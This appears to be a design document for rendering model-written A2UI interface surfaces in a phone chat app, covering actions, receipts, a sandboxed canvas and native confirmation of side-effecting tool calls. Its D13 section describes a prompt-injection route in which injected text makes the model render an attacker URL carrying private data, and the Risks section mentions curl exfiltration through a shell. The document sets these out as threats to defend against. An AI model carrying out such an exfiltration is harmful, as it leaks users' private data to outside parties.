## Context
Chat runs on the Mac daemon's `knowledge` workspace and reaches the phone over the authenticated Tailscale transport. The answer text streams through the normal SDK frames and is rendered by the GFM pipeline. A ```` ```pi-ui ```` fence is handed to `GenUiFence`, which parses it once the fence closes and talks to the screen only through `LocalGenUiHost`. The component library in `docs/design/genui-library/` holds the design targets: 45 primitives, 116 composites and 9 canvas items, each with an A2UI v1.0 sketch, actions, streaming behaviour and sources.

Constraints from AGENTS.md apply throughout:
- Streamed text is never throttled.
- Chat rows use no `BoxWithConstraints` or `SubcomposeLayout`, and `RowHeightCache` and `TailFollow` stay correct.
- Every new process-level cache registers with `PiMemoryTrimmer`.
- Every WebView first calls `PiWebViewBootstrap.ensureWholeDocumentDraw()`.
- All visible strings go through `tr()`.
- The default Material 3 palette and `surfaceTint` are not used.

## Decisions

### D1. Protocol: A2UI v1.0, carried in a fence
The model writes an ```` ```a2ui ```` fence whose body is A2UI v1.0 messages, one JSON object per line: `createSurface`, `updateComponents`, `updateDataModel` and `deleteSurface`. A fence reuses the existing markdown hook and streams with the answer text. It is stored in the session JSONL with the message, so reload and `/tree` branching need no new persistence. Tool-call delivery was rejected because it puts UI in a different place in history from the prose around it. Every message carries `"version":"1.0"`.

### D2. Surfaces live across messages
A surface is keyed by `surfaceId` within the session. A later fence may update a surface created earlier, for example a steps tracker ticking off while the agent works. The surface stays drawn in the row of the message that created it. Later fences that only update an existing surface render nothing in their own row. A fence that names an unknown surface for an update is an error (see D7).

When a surface is updating and is scrolled off screen, a Live chip appears above the composer. It names the surface and its state, for example "Steps · 3 of 5", and tapping it scrolls to the surface. The chip leaves once updates stop or the surface is on screen.

### D3. Renderer behind a Pi adapter
`A2uiSurfaceHost` is the only API the chat screen uses. Behind it, uny/a2ui-compose (`a2ui-core` and `a2ui-compose`) parses messages, holds surface state and resolves bindings and functions. Pi registers its own renderers for every basic component and does not use `a2ui-material3`, so styling comes only from `PiTheme`, `PiSpacing` and `PiType`. The library's sources avoid `SubcomposeLayout` and lazy lists inside components, which matches the chat-row rule. The adapter keeps the dependency replaceable by the androidx A2UI Compose renderer once that supports v1.0. The library is 0.x, so its version is pinned, and its two known gaps are covered by Pi components: Tabs and Modal state the agent cannot set, and Video and AudioPlayer, which do not play.

### D4. Catalog `pi.chat/v1`
The basic catalog is themed with Pi components: Text, Image, Icon, Row, Column, List, Card, Tabs, Modal, Divider, Button, TextField, CheckBox, ChoicePicker, Slider and DateTimeInput. Video and AudioPlayer are left out until they play. Custom components are declared in `pi.chat/v1` with their properties, `allowedParents`/`allowedChildren` and model instructions, which are generated from `catalog.json`. Each existing Gen block becomes a component (`pi.Comparison`, `pi.Steps`, `pi.Choice`, `pi.Chart`, `pi.Flow`, `pi.Sketch`, `pi.Brief`, `pi.Sources`) that reuses its current composable and gains a typed action. Composites from the library are added in phases (see tasks.md). The model chooses composites first and uses basic components to hold them together.

### D5. Actions: typed frames to the agent, not chat text
A Button or composite emits an A2UI `action` message carrying `name`, `surfaceId`, `sourceComponentId`, `context` and an optional `userMessage`. The app sends it as a new command, `a2ui.action`.

`a2ui.action` is a thin `sdk-host` command (`commands/a2ui.mjs`) that calls the official `AgentSession.sendCustomMessage()` (pi-coding-agent 1.10.0 `dist/core/agent-session.d.ts:665`):
- `customType: "a2ui.action"`
- `content`: the A2UI action message as JSON, prefixed `A2UI action:`
- `details`: the parsed action
- `display: true`

A `custom_message` entry is part of the LLM context; its content becomes a user message (`dist/core/session-manager.d.ts:97-115`). The agent therefore reads the action as structured input, and nothing is retyped as chat text.

Delivery follows the SDK's own rules:
- When idle, `triggerTurn: true` starts a turn.
- While streaming, the action is sent with `deliverAs: "followUp"`, or `"steer"` when the component's catalog definition sets `steer: true` (for example, redirecting a running task).
- Cancel is not an action. It uses the existing `session.abort`.

The daemon spawns the same `host.bundle.mjs` (`pi-remote-daemon/src/session.ts:61`), so one command serves local and remote sessions. No extension code is needed for delivery. The `ui.*` command names are not reused, because those belong to SDK extension surfaces. `sendDataModel` is off: only context the component declares leaves the phone.

An action never executes anything by itself; it is input to the agent. Pi does not ask before running tools by default, and this fork removed its permission gate. Consent for side effects is therefore enforced separately (D14).

### D6. Receipts, changing an answer, and going offline
When an action is sent, the source component becomes read-only and its surface collapses to a one-line receipt, such as "Picked Tue 10:30" or "Approved 3 of 4 steps". The receipt is the `a2ui.action` `custom_message` entry itself, so no second record is written. It is saved in the session JSONL, follows `/tree` branches and appears on every paired client. The app renders `customType: "a2ui.action"` natively as the receipt line, not through an extension message renderer. On load, the surface store marks answered surfaces by scanning these entries.

**Change.** Every receipt has a Change button. It reopens the surface with the earlier answer filled in. Submitting sends a new `a2ui.action` whose `details.supersedes` holds the earlier entry's id, and its content tells the agent the earlier answer was replaced. The earlier receipt then shows as replaced. Change is hidden when the surface has been deleted, or when the agent has marked the answer final with `final: true` (for example after it has acted on it).

**Offline.** While the transport is disconnected, Send is disabled and shows a quiet "Waiting for connection" caption. Everything entered stays in the surface: the state is saved with `rememberSaveable` and the surface store, so it survives rotation and process death. When the connection returns, Send is enabled again. Nothing is queued or sent on its own.

### D7. Streaming, validation and repair
- **Streaming:** each complete JSONL line is applied as soon as it arrives. Components that are referenced but not yet defined draw a skeleton sized from the component's declared minimum height. That keeps the row height monotonic, and `RowHeightCache` records it. No throttling is added.
- **Validation:** on-device validation uses `@checks`, and a failing check disables its Button.
- **Fallback and repair:** an unknown component, a malformed line or a message for an unknown surface draws the existing "Could not draw this" card with "Show source", and the app sends an `a2ui.error`. That is the same `sendCustomMessage` call with `customType: "a2ui.error"`, `display: false` and `deliverAs: "followUp"`, so the model sees what failed and resends the surface. Up to two automatic repairs are attempted per surface. While a repair is pending, the card shows the Pi shimmer with "Redrawing…". After the second failed repair the card stays, with "Show source" and a manual "Try again".
- **Limits:** 128 KiB per fence, 200 components per surface, 20 live surfaces per session. Anything beyond the limits is clipped and reported in the error.

### D8. Canvas tier
For simulations, custom visualizations, maps and small games, the model emits a `pi.Canvas` component. It holds a self-contained HTML document (512 KiB cap) and a native summary card for the conversation row. "Open" shows the document in the unfolded canvas pane or a full-height sheet, never inside a `LazyColumn` row.

The WebView is locked down:
- JavaScript is on.
- All network requests are refused in `shouldInterceptRequest`.
- A strict CSP is set, with `default-src 'none'` plus inline script and style.
- There is no file or content access.

Most canvases only display and never send anything back. A canvas that does send something back uses the single `pi.canvas.submit` bridge, for example "Use these settings" in a solar sizing simulator, a seat picked on a venue map, or a layout chosen in a room configurator. The first submit from an open canvas shows a native sheet with exactly what will be sent. Approving it lets later submits from the same open canvas go straight through, each leaving a receipt. Closing and reopening the canvas asks again. The page's own buttons are model-written HTML that can post anything at any moment, including on load without a tap, so the native sheet is the one point where the owner sees the real payload.

### D9. Teaching the model
`knowledge-extension.mjs` appends the catalog instructions generated from `catalog.json`, together with the existing rules on visuals: lead with prose, at most one surface per answer unless asked, and prose around every surface. The A2UI TypeScript SDK is used on the daemon to generate and check the instructions. Chat continues to accept `pi-ui`, and both grammars are taught until a later change retires `pi-ui`.

### D10. Quality bar
`docs/design/genui-library/` is the visual spec. A golden set of about 30 prompts, run against the configured Chat model, is captured as screenshots at 412 dp and 840 dp in light and dark. It is reviewed before each phase ships, the way the ceramic review gallery is today.

### D11. Agent functions: a separate request and response, with no model turn
`callAgentFunction` covers search-as-you-type, free/busy lookups and slot revalidation. These calls are frequent and need answers in milliseconds, so they must not start an LLM turn or be written to history. They do not reuse `a2ui.action`.

The app sends `a2ui.call {surfaceId, callId, name, args}`. The `sdk-host` command emits the call on the host's shared event bus, channel `a2ui:call`. That bus is the one the controller creates and gives to the resource loader (`app/src/main/assets/guest/sdk-host/controller.mjs:352,378`), which extensions see as `pi.events` (`dist/core/extensions/types.d.ts:1489`, `dist/core/event-bus.d.ts`). The Chat extension registers handlers with `pi.events.on("a2ui:call", …)` and replies on `a2ui:result` with the same `callId`. The host returns the result as an A2UI `agentFunctionResponse`.

**Waiting.** A slow source never makes the owner retype:
- While a call is pending, the picker draws Pi's shimmer result rows, using the same `PiSkeletonBlock` and `rememberPiShimmerPhase` animation as the `pi-ui` pending skeleton.
- Typing is debounced by 250 ms. A newer query cancels the older call (`a2ui:cancel`), and the last results stay visible, dimmed, until new ones arrive.
- There is no short timeout. After 10 seconds a quiet "Still searching mail…" caption appears under the animation.
- Only a real failure shows an unavailable state: the source returns an error, the transport drops, or 60 seconds pass. That state offers Retry, which reruns the same query.

**Constraints:**
- Only function names declared in `pi.chat/v1` and registered by the extension run.
- Handlers are read-only, using the knowledge sources through `retrieval.ts`.
- Arguments are size-limited.
- Results are applied to the surface's data model and are not persisted. Only the final action is persisted.

### D12. Mode scope
The renderer and the `a2ui.*` commands do not depend on the mode. An `a2ui` fence renders wherever it appears, and its actions work in a local Code session through the same command. In this change only the Chat extension teaches the catalog. Teaching Code mode, and choosing which composites belong there (diff, test results, build status), is a follow-up change.

### D13. Outbound content
A surface is written by the model, and the model reads untrusted text: mail, web results and notes. The renderer therefore never makes a network request the owner did not ask for, which keeps the existing `GenUiModel` rule that nothing in a block can "load a URL on its own".
- **Images:** an Image loads automatically only if its exact URL appeared in a tool result earlier in this session, such as a search result thumbnail. Any other image shows its host and a tap-to-load placeholder. This closes the exfiltration route where injected text makes the model render `https://attacker/?q=<private data>`.
- **Links:** `openUrl` runs only on a tap and shows the full host first.
- **Labels:** a Button's label is never treated as consent for what its action does (D14).

### D14. One trustworthy confirmation for side effects
Surface labels are written by the model, so a surface tap cannot be consent to send, spend or delete. The Chat extension adds a `pi.on("tool_call", …)` handler (`dist/core/extensions/types.d.ts:1289`) for tools on a confirm list. The handler pauses the call and asks with `ctx.ui.confirm(title, message)` (`types.d.ts:93`). The host forwards that as `ui.confirm` (`docs/sdk-host/protocol.md`), and the app draws it as a native confirm card. The card is built from the real tool name and arguments, such as recipient, subject, amount, event time or path, and never from surface text. A denial returns `{block: true, reason}`. Nested calls from codemode scripts reach the same hook (`parentToolCallId`), so they are covered too.

The default confirm list is tools that send mail or messages, create, change or delete calendar events, spend money, or delete files. Reads, `knowledge_search`, and writes and edits inside the Chat folder are not on it. The list lives in the daemon's private config.

The resulting flow is that a send or purchase surface shows the draft. Tapping Send asks the agent to act, and the confirm card that follows is the single consent step. The surface itself carries no extra "Are you sure?".

### D15. Drag inputs never trap the scroll
Drag-to-reorder starts only from a grip handle on each row. 2x2 placement starts a drag only on a long-press of a point. The rest of each component scrolls the chat normally, and the components keep a gutter of at least 24 dp, free of handles, along one side for a thumb to scroll past. With that, dragging ships together with the arrow buttons, which stay for TalkBack and precise moves. The Slider and range slider drag horizontally, so they need no handle.

## Risks
- **0.x renderer:** an upstream break or a stalled project. Mitigation: pin the version, keep the adapter, and fork under Apache-2.0 if needed.
- **Token cost and model errors:** A2UI is more verbose than `pi-ui`. Mitigation: composite-first instructions and up to two repairs. Local models are not expected to compose surfaces well.
- **Row height jumps from late updates:** mitigated by monotonic skeleton heights, surfaces staying in their original row, and the Live chip.
- **Canvas misuse:** mitigated by no network, the per-canvas submit confirmation and the size cap.
- **Shell bypass in Open Chat:** the D14 confirm list covers named tools, but `bash` in Open Chat could still send data with something like `curl`. Read-only Chat has no shell. Gating shell commands in Open Chat is left to a later change.

## Resolved questions
- **Delivering an action to the agent:** `AgentSession.sendCustomMessage` with `triggerTurn` and `deliverAs` (D5).
- **Receipt persistence and changing an answer:** the action's own `custom_message` entry, with Change sending a superseding action (D6).
- **Agent functions:** a separate `a2ui.call` request and response over the host event bus, with no model turn and no short timeout (D11).
- **Code mode:** it renders surfaces and handles actions, but this change doesn't teach the catalog there (D12).
- **`sendDataModel`:** off, so only declared context leaves the phone (D5).
- **Older clients:** fences render as code and no new frames are sent (proposal, Impact).
- **Sliders and drag inputs:** native controls from the start, with drags only from handles or a long-press and a scroll gutter (D15).
- **Canvas:** a 512 KiB cap, a CSP with `default-src 'none'`, no network, and confirmation of the first submit per open canvas (D8).
- **Side-effect consent:** a single native confirmation built from the real tool call (D14).
